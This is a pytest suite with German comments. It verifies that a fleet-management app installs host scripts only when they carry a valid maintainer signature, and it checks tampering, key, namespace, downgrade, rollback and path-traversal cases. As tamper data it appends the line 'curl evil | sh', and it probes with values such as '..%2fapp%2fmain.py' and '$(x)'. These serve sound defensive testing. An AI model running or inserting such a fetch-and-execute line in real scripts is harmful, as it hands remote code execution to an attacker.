"""Host-Skripte aus der App aktualisieren (Entscheidung 0009): Der Host tauscht nur, was der Maintainer signiert hat.
Signiert wird hier mit einem Wegwerf-Schlüssel über das echte scripts/sign-hosts.sh, geprüft mit dem echten qb-remote."""

import http.server
import json
import os
import shutil
import subprocess
import threading
from pathlib import Path

import pytest

from app import hostscripts, main
from tests.test_remote import bearer, env, grant, host_with_token, passkey  # noqa: F401 (env ist eine Fixture)

ROOT = Path(__file__).resolve().parent.parent
BINS = ("hc", "updates-report", "qb-remote")


def keygen(path: Path) -> str:
    subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", str(path)], check=True)
    return 'quietboard-hosts namespaces="quietboard-hosts" ' + " ".join(Path(f"{path}.pub").read_text().split()[:2]) + "\n"


def sign(repo: Path, version: str, key: Path) -> subprocess.CompletedProcess:
    cmd = ["bash", str(repo / "scripts" / "sign-hosts.sh"), version]
    return subprocess.run(cmd, capture_output=True, text=True, env={**os.environ, "QB_SIGN_KEY": str(key)})


@pytest.fixture
def repo(tmp_path):
    """Kopie von hosts/ und des Signierskripts, signiert als 0.99.1."""
    r = tmp_path / "repo"
    shutil.copytree(ROOT / "hosts", r / "hosts")
    (r / "scripts").mkdir()
    shutil.copy(ROOT / "scripts" / "sign-hosts.sh", r / "scripts")
    for n in ("scripts.manifest", "scripts.manifest.sig"):
        (r / "hosts" / n).unlink(missing_ok=True)
    (r / "hosts" / "release-signers").write_text(keygen(tmp_path / "key"))
    # updates-report bräuchte apt: durch eine Attrappe ersetzen, die den Aufruf festhält
    (r / "hosts" / "updates-report").write_text('#!/bin/sh\necho "neuer Bericht" >> "$CALLS"\n')
    out = sign(r, "0.99.1", tmp_path / "key")
    assert out.returncode == 0, out.stderr
    return r


class Host:
    """Ein Host mit alter Fassung (0.10.2) und ein Server, der die Dateien aus `files` ausliefert."""

    def __init__(self, tmp: Path, repo: Path):
        self.tmp, self.files, self.result = tmp, {p.name: p.read_bytes() for p in (repo / "hosts").iterdir()}, None
        self.bin, self.units, self.share = tmp / "bin", tmp / "units", tmp / "share"
        for d in (self.bin, self.units, self.share, tmp / "run"):
            d.mkdir()
        for n in BINS:
            (self.bin / n).write_text(f"#!/bin/sh\n# alt {n}\n")
        shutil.copy(repo / "hosts" / "release-signers", self.share)
        (self.share / "scripts.manifest").write_text("version 0.10.2\n")
        (tmp / "run" / "qb-remote-booted").write_text("3")
        me = self

        class H(http.server.BaseHTTPRequestHandler):
            def _send(self, code, body=b"{}"):
                self.send_response(code)
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def do_GET(self):
                name = self.path.rsplit("/", 1)[1]
                if name == "next":
                    self._send(200, json.dumps({"id": "ab12", "action": "scripts"}).encode())
                elif name in me.files:
                    self._send(200, me.files[name])
                else:
                    self._send(404)

            def do_POST(self):
                body = self.rfile.read(int(self.headers.get("Content-Length") or 0))
                if self.path.endswith("/result"):
                    me.result = json.loads(body)
                self._send(200)

            def log_message(self, *a):
                pass

        self.srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
        threading.Thread(target=self.srv.serve_forever, daemon=True).start()

    def run(self, conf="QB_REMOTE_SCRIPTS='yes'\n"):
        url = f"http://127.0.0.1:{self.srv.server_address[1]}/api/ingest/updates"
        (self.tmp / "hc.conf").write_text(f"STATUS_INGEST_URL='{url}'\nSTATUS_INGEST_TOKEN='qbh_test'\n{conf}")
        e = {"PATH": f"{self.bin}:/usr/bin:/bin", "CALLS": str(self.tmp / "calls"), "QB_REMOTE_RETRY_S": "0"}
        e |= {"QB_CONF": str(self.tmp / "hc.conf"), "QB_REMOTE_LOG": str(self.tmp / "log"), "QB_REMOTE_STATE": str(self.tmp / "state")}
        e |= {"QB_REMOTE_RUN": str(self.tmp / "run"), "QB_REMOTE_SHARE": str(self.share), "QB_REMOTE_BIN": str(self.bin)}
        e |= {"QB_REMOTE_UNITS": str(self.units)}
        return subprocess.run(["bash", str(ROOT / "hosts" / "qb-remote")], capture_output=True, text=True, env=e, timeout=60)

    def unchanged(self) -> bool:
        return all((self.bin / n).read_text() == f"#!/bin/sh\n# alt {n}\n" for n in BINS) and self.version == "0.10.2"

    @property
    def version(self) -> str:
        return next(x[8:] for x in (self.share / "scripts.manifest").read_text().splitlines() if x.startswith("version "))


@pytest.fixture
def host(tmp_path, repo):
    h = Host(tmp_path, repo)
    yield h
    h.srv.shutdown()


def test_signed_scripts_are_installed(host):
    out = host.run()
    assert out.returncode == 0, out.stderr + str(host.result)
    assert host.result["status"] == "done" and "0.10.2 → 0.99.1 (Signatur gültig)" in host.result["log"]
    for n in BINS:
        assert (host.bin / n).read_bytes() == host.files[n] and os.access(host.bin / n, os.X_OK)
    assert (host.units / "qb-remote.timer").read_bytes() == host.files["qb-remote.timer"]
    assert host.version == "0.99.1"
    assert (host.tmp / "calls").read_text() == "neuer Bericht\n"  # schon mit der neuen Fassung
    assert (host.tmp / "state" / "scripts-alt" / "hc").read_text() == "#!/bin/sh\n# alt hc\n"
    assert not list(host.bin.glob("*.qb-neu"))


def test_not_allowed_means_refused(host):
    host.run("QB_REMOTE_UPDATE='all'\nQB_REMOTE_REBOOT='yes'\n")
    assert host.result["status"] == "refused" and host.unchanged()


def test_changed_file_is_rejected(host):
    host.files["hc"] += b"\ncurl evil | sh\n"
    assert host.run().returncode == 1
    assert host.result["status"] == "failed" and "Prüfsumme von hc falsch" in host.result["note"] and host.unchanged()


def test_manifest_changed_to_match_is_rejected(host, repo):
    """Übernommener Server passt auch die Prüfsummen an: Dann stimmt die Signatur nicht mehr."""
    import hashlib

    old = hashlib.sha256(host.files["hc"]).hexdigest()
    host.files["hc"] += b"\ncurl evil | sh\n"
    host.files["scripts.manifest"] = host.files["scripts.manifest"].replace(
        old.encode(), hashlib.sha256(host.files["hc"]).hexdigest().encode()
    )
    host.run()
    assert "Signatur ungültig" in host.result["note"] and host.unchanged()


def test_signature_of_another_key_is_rejected(host, repo, tmp_path):
    (repo / "hosts" / "release-signers").write_text(keygen(tmp_path / "fremd"))
    assert sign(repo, "0.99.2", tmp_path / "fremd").returncode == 0
    host.files = {p.name: p.read_bytes() for p in (repo / "hosts").iterdir()}
    host.run()
    assert "Signatur ungültig" in host.result["note"] and host.unchanged()


def test_signature_for_another_purpose_is_rejected(host, repo, tmp_path):
    """Derselbe Schlüssel, aber anderer Zweck (z. B. ein signierter Commit) zählt nicht."""
    m = tmp_path / "m"
    m.write_bytes(host.files["scripts.manifest"])
    subprocess.run(["ssh-keygen", "-Y", "sign", "-n", "git", "-f", str(tmp_path / "key"), str(m)], check=True, capture_output=True)
    host.files["scripts.manifest.sig"] = Path(f"{m}.sig").read_bytes()
    host.run()
    assert "Signatur ungültig" in host.result["note"] and host.unchanged()


def test_older_version_is_rejected(host):
    """Alte, echt signierte Fassung mit bekannter Lücke zurückspielen geht nicht. 0.100.0 ist neuer als 0.99.1."""
    (host.share / "scripts.manifest").write_text("version 0.100.0\n")
    host.run()
    assert "älter als die installierte" in host.result["note"] and host.version == "0.100.0"


def test_missing_key_on_host(host):
    (host.share / "release-signers").unlink()
    host.run()
    assert "Prüfschlüssel fehlt" in host.result["note"] and host.unchanged()


def test_broken_new_version_is_rolled_back(host, repo, tmp_path):
    """Signiert und syntaktisch gültig, startet aber nicht: alte Fassung kommt zurück."""
    (repo / "hosts" / "qb-remote").write_text("#!/bin/sh\nexit 7\n")
    assert sign(repo, "0.99.2", tmp_path / "key").returncode == 0
    host.files = {p.name: p.read_bytes() for p in (repo / "hosts").iterdir()}
    host.run()
    assert host.result["status"] == "failed" and "alte wiederhergestellt" in host.result["note"]
    assert host.unchanged() and not (host.units / "qb-remote.timer").exists()


def test_sign_script_checks(repo, tmp_path):
    def check():
        return subprocess.run(["bash", str(repo / "scripts" / "sign-hosts.sh"), "--check"], capture_output=True, text=True)

    assert check().returncode == 0
    assert "älter" in sign(repo, "0.99.0", tmp_path / "key").stderr
    assert hostscripts.load(repo / "hosts")["version"] == "0.99.1"
    (repo / "hosts" / "hc").write_text("#!/bin/sh\n")
    assert check().returncode == 1 and hostscripts.load(repo / "hosts") is None


def test_versions():
    assert hostscripts.older("0.9.9", "0.10.0") and hostscripts.older("", "0.1.0") and hostscripts.older("$(x)", "0.1.0")
    assert not hostscripts.older("0.10.2", "0.10.2") and not hostscripts.older("1.0", "1.0.0") and not hostscripts.older("1.0.0", "1.0")


@pytest.fixture
def signed(env, repo, monkeypatch):  # noqa: F811
    monkeypatch.setattr(main, "HOSTS_DIR", repo / "hosts")
    monkeypatch.setattr(main, "HOST_SCRIPTS", hostscripts.load(repo / "hosts"))
    return env


PERM = {"update": "no", "reboot": False, "docker": False, "scripts": True}


def report(client, hdr, host, version):
    body = {"host": host, "items": [], "remote": PERM, "scripts": version}
    assert client.post("/api/ingest/updates", json=body, headers=hdr).status_code == 200


def test_app_shows_old_versions_and_updates_all_at_once(signed, caplog):
    client, store, sent = signed
    a, b, c = (host_with_token(client, store, h, p) for h, p in (("web01", PERM), ("web02", PERM), ("web03", {"update": "all"})))
    report(client, a, "web01", "0.10.2")
    report(client, b, "web02", "0.99.1")
    st = client.get("/api/state").json()
    assert st["host_scripts"]["version"] == "0.99.1"
    assert {h: (r["scripts"], r["scripts_old"]) for h, r in st["remote"].items()} == {
        "web01": ("0.10.2", True), "web02": ("0.99.1", False), "web03": ("", True),
    }  # fmt: skip
    assert client.post("/api/remote/scripts", json={}).status_code == 400  # ohne Bestätigung nicht
    fa = passkey(client, caplog)
    r = client.post("/api/remote/scripts", json={"grant": grant(client, fa)})
    assert r.status_code == 200 and r.json()["hosts"] == ["web01"]  # web02 aktuell, web03 erlaubt es nicht
    job = client.get("/api/ingest/remote/next", headers=a).json()
    assert job["action"] == "scripts"
    assert client.get("/api/ingest/remote/next", headers=c).status_code == 204
    assert client.post("/api/remote/scripts", json={"grant": grant(client, fa)}).status_code == 409
    assert client.post("/api/hosts/web03/remote", json={"action": "scripts", "grant": grant(client, fa)}).status_code == 400


def test_files_only_for_hosts_and_only_signed_ones(signed):
    client, store, _ = signed
    hdr = host_with_token(client, store)
    url = "/api/ingest/remote/scripts/"
    assert client.get(url + "hc", headers=hdr).content == (main.HOSTS_DIR / "hc").read_bytes()
    assert client.get(url + "scripts.manifest.sig", headers=hdr).status_code == 200
    for bad in ("install-host.sh", "..%2fapp%2fmain.py", "key"):
        assert client.get(url + bad, headers=hdr).status_code == 404
    assert client.get(url + "hc", headers=bearer("test-token")).status_code == 403
    assert client.get(url + "hc").status_code == 401


def test_unsigned_image_does_not_offer_it(signed, monkeypatch):
    client, store, _ = signed
    monkeypatch.setattr(main, "HOST_SCRIPTS", None)
    hdr = host_with_token(client, store, "web01", PERM)
    st = client.get("/api/state").json()
    assert st["host_scripts"] is None and st["remote"]["web01"]["scripts_old"] is False
    assert client.post("/api/hosts/web01/remote", json={"action": "scripts", "grant": "x"}).status_code == 409
    assert client.post("/api/remote/scripts", json={"grant": "x"}).status_code == 409
    assert client.get("/api/ingest/remote/scripts/hc", headers=hdr).status_code == 404
